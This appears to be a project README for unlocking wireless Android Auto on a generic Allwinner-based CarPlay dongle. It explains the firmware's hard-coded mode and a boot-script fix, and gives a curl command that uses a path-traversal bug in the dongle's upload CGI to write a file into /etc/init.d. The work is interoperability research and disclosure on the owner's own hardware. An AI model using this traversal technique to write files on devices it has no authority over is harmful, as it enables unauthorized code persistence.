# aibox-aa-unlock

Unlock a cheap "wired-to-wireless" 2-in-1 dongle that is **stuck in CarPlay mode**
and refuses to start **wireless Android Auto** — without flashing firmware,
without opening the case, and reversibly.

Verified on an `aibox-bt-*` dongle (Allwinner V851s, Tina Linux) in a VW Golf 8
with a OnePlus 12: after the fix the dongle switched from CarPlay to Android Auto
and wireless AA connected in the car.

> ⚠️ This modifies **your own** device for interoperability (to use Android Auto).
> No warranty — see [Safety & legal](#safety--legal). It does **not** flash or
> replace firmware.

---

## Symptoms (is this your problem?)

- In the car you only ever get the **CarPlay** icon, never Android Auto — even
  though the dongle is a "2-in-1 / CarPlay + Android Auto" model.
- On an Android phone, pairing succeeds but Android Auto hangs on
  **"Connecting…"** and restarts after ~12 seconds, over and over.
- Phone logcat shows the wireless projection handshake timing out:
  `WPP_CONNECTION_FIRST_MESSAGE_TIMEOUT`.
- The dongle's own log (`sdDongle_*.log`, downloadable from its web panel)
  contains, on every attempt:

  ```
  ##sd bt event:AA
  mConnectedFlag:1 mPhoneType:0
  persist.suding.connect.type is set carplay, so auto can not start
  ```

If that last line is there, this repo is for you.

## Affected devices

These generic AliExpress-style boxes share one firmware family:

- SoC **Allwinner V851s**, Tina Linux (OpenWRT/buildroot).
- A Wi-Fi AP named **`aibox-bt-XXXX`** (password usually `88888888`).
- A web panel at **`http://192.168.1.101`** (connect your PC/phone to the
  dongle's Wi-Fi first). `http://192.168.1.101/cgi-bin/getversion.cgi` reports
  `platform=v851s`.

Variants differ by `custom=` / `system_version=` string. The tested unit was
`custom=beisaileC`, `system_version=202508212046C`. Other variants very likely
work the same way, but treat anything not matching the symptoms above with care.

## Root cause

The firmware hard-codes the mode. In `/etc/init.d/S08custom_config`:

```sh
box_type=cp
...
elif [ $box_type == "cp" ]; then
    setprop persist.suding.connect.type carplay   # forced on EVERY boot
elif [ $box_type == "aa" ]; then
    setprop persist.suding.connect.type auto
```

So the box can do Android Auto, but this unit is pinned to CarPlay. A **factory
reset does not help** — it clears properties, but `S08custom_config` rewrites
`carplay` on the next boot.

## The fix

Drop one extra boot script, `/etc/init.d/S08zz<timestamp>.sh`, that sets the
mode to Android Auto. At boot, `rc.final` sources every `/etc/init.d/S??*.sh`
in glob order; our file sorts **after** `S08custom_config` and **before** `S09`
(which starts the projection daemon), so it wins:

```sh
setprop persist.suding.connect.type auto
sed -i 's/box_type=[a-z][a-z]*/box_type=aa/' /etc/init.d/S08custom_config 2>/dev/null
```

We write it through a path-traversal bug in the dongle's own OTA-upload CGI
(`downfile.cgi`) — no root shell, no reflash. Full write-up:
[docs/analysis.md](docs/analysis.md).

## How to apply

**Prerequisites:** connect your computer to the dongle's Wi-Fi
(`aibox-bt-*`, password `88888888`) and confirm `http://192.168.1.101` loads.
`curl` is required (built into Windows 10+, macOS, Linux).

### A) One command (recommended)

Linux / macOS:
```sh
scripts/apply.sh --mode auto
```

Windows (PowerShell):
```powershell
scripts\apply.ps1 -Mode auto
```

The script generates the boot file, computes its md5, uploads it, and checks
for `file check success` in the response.

### B) Manual (curl)

```sh
# md5 of fix/S08zfix.sh, lower-case hex:
MD5=$(md5sum fix/S08zfix.sh | awk '{print $1}')
curl -F "chunk=@fix/S08zfix.sh;filename=../../../etc/init.d/S08zfix.sh:$MD5.2;type=application/octet-stream" \
     http://192.168.1.101/cgi-bin/downfile.cgi
```
A successful response ends with `file check success`.

### Then, in both cases

1. **Power-cycle the dongle** (unplug, wait ~3 s, plug back in) — the boot
   script only runs at startup.
2. On your phone, **forget** `aibox-bt-*` in Bluetooth and **pair it again**
   (the mode changed, so a clean pairing is more reliable).
3. Start the car and open the CarPlay/Android Auto icon — it should now lead to
   **Android Auto**.

## Verify

- Plug the dongle into a PC: its USB vendor ID should now read **`18D1`**
  (Google / Android). Before the fix it was **`05AC`** (Apple — it was
  impersonating an iPhone for CarPlay).
- In the car: wireless Android Auto connects instead of hanging on "Connecting…".

## Switch back to CarPlay / between modes

```sh
scripts/apply.sh --mode carplay           # Linux/macOS
scripts\apply.ps1 -Mode carplay           # Windows
```

**How switching works (and a caveat):** `downfile.cgi` opens files in *append*
mode and offers no way to delete a file outside its upload directory, so an
existing boot script can't be cleanly overwritten or removed through the panel.
Instead, every run writes a **new** file `S08zz<epoch>.sh`. Since `rc.final`
runs them in sorted order and the largest timestamp runs last, the most recent
one always wins — so you can flip auto↔carplay as many times as you like.

The side effect: a few tiny `S08zz*.sh` files accumulate in `/etc/init.d/`.
They're harmless (only the last one's `setprop`/`sed` matters). The manual
CarPlay revert file is [fix/S08zzrevert.sh](fix/S08zzrevert.sh).

## How it works

See [docs/analysis.md](docs/analysis.md) for the full reverse-engineering trail
(firmware layout, the `downfile.cgi` traversal, the boot sequence, and why other
vectors like `submition.cgi` command injection don't work on this build). The
analysis tools are in [docs/tools/](docs/tools/).

## Safety & legal

- **Your own device, nobody else's.** Everything here is meant to run against a
  dongle **you own and physically possess**, over its own local Wi-Fi AP. There
  is no remote target, no third-party system, and no access to anyone else's
  data. You are reconfiguring your own hardware — flipping a mode flag
  (`persist.suding.connect.type`) the firmware already supports — not breaking
  into a system that isn't yours.
- **Purpose: interoperability and education.** The goal is to make the box speak
  **Android Auto**, an open standard it was built to support, with your own
  phone. This is interoperability research and documentation, in the spirit of
  the EU Software Directive (2009/24/EC) reverse-engineering-for-interoperability
  provisions. It is **not** a tool for circumventing access controls on
  copyrighted content, bypassing DRM, or attacking devices or systems you do not
  own — and must not be used that way.
- **Responsible disclosure of the `downfile.cgi` path traversal.** The fix
  relies on a genuine path-traversal bug in the dongle's OTA-upload CGI. These
  boxes are anonymous, white-label AliExpress devices from an unnamed OEM: there
  is no vendor security contact, no advisory channel, no published firmware
  source, and no realistic way to reach whoever maintains the `beisaileC`
  build. Disclosure here is therefore the only practical route, and it serves
  owners of an already-shipped product, not attackers — the bug is only reachable
  by someone already on the device's own local Wi-Fi, i.e. its owner. If a vendor
  contact for this firmware family becomes known, a coordinated-disclosure note
  will be added here.
- **No warranty.** You run this at your own risk; it may void the device
  warranty. The fix is low-risk by design (a sourced boot script running in a
  subshell can't stop boot), but you accept responsibility.
- **Do not** flash firmware from unofficial sources onto these boxes — a failed
  full upgrade mid-write is how people brick them. The included method avoids
  that entirely.
- This repository ships **no manufacturer firmware or binaries** (copyright).
  The analysis describes them; obtain any firmware from the manufacturer's own
  OTA server yourself if you want to reproduce the research.

## Photos

| | |
|---|---|
| ![Dongle plugged into the car's USB port](images/front.jpg) | ![Car head-unit showing "Please connect Bluetooth aibox-bt-2EFE"](images/carradio.jpg) |
| **The dongle plugged in.** Blue LED with the CarPlay/AA icon lit. | **Head-unit waiting for pairing.** VW Golf 8 screen, firmware `202508212046C`. |
| ![Retail packaging — "Wireless Car Adapter"](images/package.jpg) | ![Web panel at 192.168.1.101](images/webpanel.jpg) |
| **Box label.** A generic "2-in-1" dongle with both CarPlay and Android Auto logos — yet only CarPlay works out of the box. | **Admin panel (192.168.1.101).** Config page showing audio, Wi-Fi, GPS settings and car info (`VW380/0EU_K`). Connect to the dongle's Wi-Fi to reach it. |

## Credits

Reverse-engineered and documented from a single unit. Inspired by the
[nisargjhaveri/WirelessAndroidAutoDongle](https://github.com/nisargjhaveri/WirelessAndroidAutoDongle) community. PRs with results from other
`v851s` variants welcome.
